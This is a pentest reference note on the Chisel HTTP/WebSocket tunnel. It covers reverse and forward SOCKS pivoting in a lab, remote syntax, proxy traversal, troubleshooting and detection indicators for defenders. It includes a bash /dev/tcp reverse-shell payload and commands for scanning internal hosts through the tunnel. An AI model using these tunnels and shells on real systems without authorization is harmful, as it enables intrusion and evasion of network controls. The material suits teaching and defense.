---
title: "Chisel"
created: 2026-12-25
updated: 2026-12-25
type: tool
tags: [tool, network, pivoting, linux, windows]
---

# Chisel

Chisel is a TCP and UDP tunnel in one program. It connects over **HTTP**, switches to a **WebSocket**, and runs an **SSH** session inside it. That makes it useful where SSH itself is blocked but web traffic may leave.

The same binary is server and client, and builds exist for Linux, Windows and macOS. Everything below was run with version **1.13.1** (December 2026). [[Pivoting Basics]] describes the lab network and when to pick another tool.

---

## How It Works

![The client asks for an upgrade over HTTP, both sides switch to a WebSocket, and an SSH session starts inside it. All tunnels share that one connection.](../Attachments/figures/chisel-connection-layers.svg)

1. The client sends an ordinary HTTP request, `GET /`, and asks to change the protocol: `Upgrade: websocket`
2. The server answers `101 Switching Protocols`. From here on it's no longer HTTP. A **WebSocket** is a channel on the same TCP connection through which both sides may send at any time
3. Both speak SSH inside that channel. The server proves its key and the encryption starts. Only then does the client send its password, already encrypted
4. Every tunnel runs through this one TCP connection

Two facts follow from that. The traffic is **always encrypted**, even over `http://`, because the encryption is SSH and not TLS. And a proxy that reads the HTTP traffic has to support WebSockets, or nothing works. A proxy that only passes a `CONNECT` tunnel through doesn't notice them.

### Who is server, who is client?

This confuses everyone once. The server is only the side that **waits for the first connection**. Who may open tunnels in which direction is a separate choice:

| | Server runs on | Client runs on | Use when |
|---|---------------|----------------|----------|
| **Reverse** (normal in a pentest) | Your machine, with `--reverse` | The pivot | The pivot can connect out |
| **Forward** | The pivot, with `--socks5` | Your machine | You can connect in to the pivot |

---

## Reverse SOCKS: the Standard Case

One command on each side gives you a [[SOCKS Proxies|SOCKS proxy]] into the internal network.

![The client on the pivot connects out to your server. The server then listens on port 1080 on your machine, and whatever you send there leaves from the pivot.](../Attachments/figures/chisel-reverse-socks.svg)

**On your machine:**

```bash
chisel server --reverse -p 8000 --auth lab:Harbor-Slate-27
```

```text
server: Reverse tunnelling enabled
server: Fingerprint Ns6oc2HfqU4uWDee8Q8oAKi/ayPYMU1LGnJgNdHYSKc=
server: User authentication enabled
server: Listening on http://0.0.0.0:8000
```

**On the pivot,** with the fingerprint that your server printed:

```bash
./chisel client --auth lab:Harbor-Slate-27 \
  --fingerprint 'Ns6oc2HfqU4uWDee8Q8oAKi/ayPYMU1LGnJgNdHYSKc=' \
  192.0.2.10:8000 R:socks
```

The server now listens on `127.0.0.1:1080` on **your** side. Use it from anything that speaks SOCKS:

```bash
curl --proxy socks5h://127.0.0.1:1080 http://10.20.30.15/
proxychains4 -q nmap -sT -Pn -n -p 22,80,445 10.20.30.15      # see the Proxychains note
```

- **`--auth`** keeps strangers off your server. Without it, everyone who finds port 8000 can open tunnels.
- **`--fingerprint`** protects the client from a server that only pretends to be yours. The key is new at every start, so the value changes unless you save a key with `--keygen` and load it with `--keyfile`.

---

## Reading a Remote

Everything after the server address is a **remote**, and you can give several at once. The full form has four parts, and `R:` in front reverses the direction:

```
R:<listen address>:<listen port>:<target address>:<target port>
└─ with R: the SERVER listens and the CLIENT opens the connection
   without: the CLIENT listens and the SERVER opens the connection
```

| Remote | Listens on | Leads to |
|--------|------------|----------|
| `R:socks` | Server, `127.0.0.1:1080` | Anything the client can reach |
| `R:8081:10.20.30.15:80` | Server, port 8081 | Port 80 on the file server |
| `R:3000` | Server, port 3000 | Port 3000 on the client's own loopback |
| `socks` | Client, `127.0.0.1:1080` | Anything the server can reach (server needs `--socks5`) |
| `9001:127.0.0.1:9001` | Client, port 9001 | Port 9001 on the server |
| `R:1.1.1.1:53/udp` | Server, port 53 UDP | A DNS server, over UDP |

> **Mind the default listen address.** For `socks` it is `127.0.0.1`. For every other remote it is `0.0.0.0`, all interfaces. `R:3000` therefore offers the client's private service on your machine's whole network. Write `R:127.0.0.1:3000:127.0.0.1:3000` if only you should reach it.

### A service that listens only on the pivot's loopback

A typical find: an admin page on `127.0.0.1:3000` of the web server. `R:127.0.0.1:3000:127.0.0.1:3000` brings it to `http://127.0.0.1:3000` on your machine. No SOCKS needed.

### A way back for reverse shells

Internal hosts can't route to you. Without `R:`, the **pivot** listens and your server makes the last hop, so an internal host can connect to the pivot instead:

![The file server connects to port 9001 on the pivot. The Chisel client there passes it through the tunnel to your listener on port 9001.](../Attachments/figures/chisel-shell-relay.svg)

```bash
# pivot: listen on the inner interface only, hand over to your listener
./chisel client --auth lab:Harbor-Slate-27 192.0.2.10:8000 R:socks 10.20.30.5:9001:127.0.0.1:9001

# you
nc -lvnp 9001

# payload on the internal host connects to the PIVOT
bash -c 'bash -i >& /dev/tcp/10.20.30.5/9001 0>&1'
```

---

## Forward Mode: You Connect In

Chisel works without `--reverse` too. It's the same split as with [[Shells and Listeners#Reverse vs. Bind Shells|bind and reverse shells]]: here the pivot **waits**, and you make the first connection.

![Your client connects in to the Chisel server on the pivot. The SOCKS door opens on your machine, at the client, and the pivot connects to the target.](../Attachments/figures/chisel-forward-socks.svg)

```bash
# pivot: the server, it also answers the SOCKS requests
./chisel server --socks5 -p 8443 --auth lab:Harbor-Slate-27

# you: the client, no R: in front
chisel client --auth lab:Harbor-Slate-27 192.0.2.45:8443 socks 127.0.0.1:8081:10.20.30.15:80
```

For your tools nothing changes. The door is `127.0.0.1:1080` on your machine in both modes. In forward mode your client opens it at its start, even before the tunnel is up, so an open port 1080 doesn't prove that the tunnel works.

| | Reverse | Forward |
|---|---------|---------|
| **First connection** | Pivot → you | You → pivot |
| **Needs** | A way out from the pivot | A port on the pivot that you can reach from outside |
| **Server flag** | `--reverse` | `--socks5` |
| **Remote** | `R:socks` | `socks` |
| **Risk** | Your server is open to the internet | The pivot has a new open port that anyone can find |

In the lab a firewall on the web server dropped all new incoming connections. The forward client waited and got nothing. The reverse client connected at once.

---

## Why the Answers Come Back

If nobody can connect in to the pivot, how do your requests get there in reverse mode? Because you never open a connection to it. The pivot opened **one**, and TCP works in both directions once it is established. Your requests travel to the pivot as if they were answers.

A stateful firewall allows exactly that. It remembers who started a connection, by the first SYN, and then lets packets of that connection pass both ways:

![The pivot sends the first SYN out and the firewall remembers the connection. Your request comes back on the same connection and passes. A new connection from outside is dropped.](../Attachments/figures/pivot-stateful-return.svg)

The counters of the lab firewall after one reverse tunnel and one try from outside:

```text
pkts  target
  21  ACCEPT   ctstate RELATED,ESTABLISHED     <- the reverse tunnel, your requests included
   5  DROP                                     <- the attempts to connect in
```

It follows that the connection has to **stay open**. Chisel sends a small keepalive every 25 seconds for that, and reconnects by itself when the connection breaks. [[Netfilter]] explains the connection table.

---

## Through a Company Proxy

If the pivot reaches the internet only through a web proxy, name it:

```bash
./chisel client --proxy http://proxyuser:pass@10.20.30.3:3128 https://tunnel.example.com R:socks
```

`https://` adds TLS around everything, which many proxies insist on. The server then needs a certificate: `--tls-domain` fetches one from Let's Encrypt and requires port 443, `--tls-key` and `--tls-cert` take your own.

---

## Common Failures

| Message or symptom | Cause | Fix |
|--------------------|-------|-----|
| `Reverse port forwarding not enabled on server` | Server started without `--reverse` | Restart it with the flag |
| `Authentication failed` | Wrong `--auth`, on one side | Compare both. A value without a colon stops the program at start |
| `Server cannot listen on R:127.0.0.1:1080=>socks` (reverse) or `Client cannot listen on 127.0.0.1:1080=>socks` (forward) | Another program already uses the port on that side | Choose another: `R:1081:socks` or `1081:socks` |
| Connected, but SOCKS requests fail (forward mode) | Server without `--socks5`, or an `--authfile` without a `socks` entry | Since 1.12 the authfile needs an entry that matches `socks` |
| The client dies when the shell closes | It was a child of the shell | `nohup ./chisel client ... >/dev/null 2>&1 &` |
| UDP doesn't work through SOCKS | `socks` is TCP only | `R:udpsocks`, from version 1.13 on **both** sides |

---

## Detection and Defense

It's often said that Chisel looks like normal web traffic. That is half true. **SOCKS is never readable on the network.** In the clear it exists only on your loopback interface, between your tool and Chisel. From there the request travels through the tunnel, encrypted, and Chisel on the pivot reads and answers it. In the lab capture there was no trace of the target address or of the page:

| Text searched in the capture | Your loopback | Network, `http://` | Network, `https://` |
|------------------------------|---------------|--------------------|---------------------|
| `10.20.30.15` | yes | no | no |
| Content of the page | yes | no | no |
| `chisel-v3` in the WebSocket request | no | **yes** | no |
| `SSH-chisel-v3-server` | no | **yes** | no |
| Server name | no | **yes**, as `Host` | **yes**, in the TLS handshake |

- **Over plain HTTP the tool gives its name.** The request asks for the protocol `chisel-v3`, and the server's SSH greeting stands readable inside the WebSocket. One text search finds it:

```text
GET / HTTP/1.1
Host: 192.0.2.10:8000
User-Agent: Go-http-client/1.1
Connection: Upgrade
Sec-WebSocket-Protocol: chisel-v3
Upgrade: websocket
```

- **Over TLS the name is gone, the behaviour stays.** A firewall still sees the server name and certificate, the TLS fingerprint of a Go program (JA3) instead of a browser's, one connection that lives for hours, and a small packet in each direction every 25 seconds (the default of `--keepalive`) while nothing else happens.
- **A proxy that decrypts TLS** sees the plain HTTP request again, `chisel-v3` included. The SSH layer inside stays closed to it, but it can block the upgrade.
- **The server introduces itself.** Without `--backend`, `/health` answers `OK` and `/version` answers with the version number, here `1.13.1`. A defender who finds an unknown web port can check it in one request. `--backend` makes the server pass normal requests to a real website instead.
- **On the pivot:** an unknown Go binary of about 12 MB with one long outgoing connection, and new connections to the inside from the same process.
- **On inner hosts:** the pivot's address in the logs, at times when nobody should be working there.

**What helps:** outgoing traffic from servers only to named destinations, a proxy that inspects TLS and allows WebSockets only where they are needed, and application allowlisting on servers. Real intruders use the tool too: ATT&CK lists Scattered Spider with Chisel under **T1572**, connecting to `trycloudflare.com` addresses.

**After the test:** stop the client, delete the binary, and note both in the report.

---

## Related Notes

- [[Pivoting Basics]] — the lab network, shapes and tool choice
- [[SOCKS Proxies]] — what your tool and the proxy say to each other
- [[Proxychains]] — programs without SOCKS support
- [[Ligolo-ng]] — a routed tunnel instead of a proxy
- [[SSH Tunnels]] — the same directions with SSH
- [[Sessions and Full-Duplex Communication]] — what a WebSocket upgrade is

## References

- [Chisel: README](https://github.com/jpillora/chisel)
- [Chisel: releases](https://github.com/jpillora/chisel/releases)
- [RFC 6455: The WebSocket Protocol](https://www.rfc-editor.org/rfc/rfc6455)
- [Linux manual: conntrack states, iptables-extensions(8)](https://man7.org/linux/man-pages/man8/iptables-extensions.8.html)
- [MITRE ATT&CK: Protocol Tunneling (T1572)](https://attack.mitre.org/techniques/T1572/)
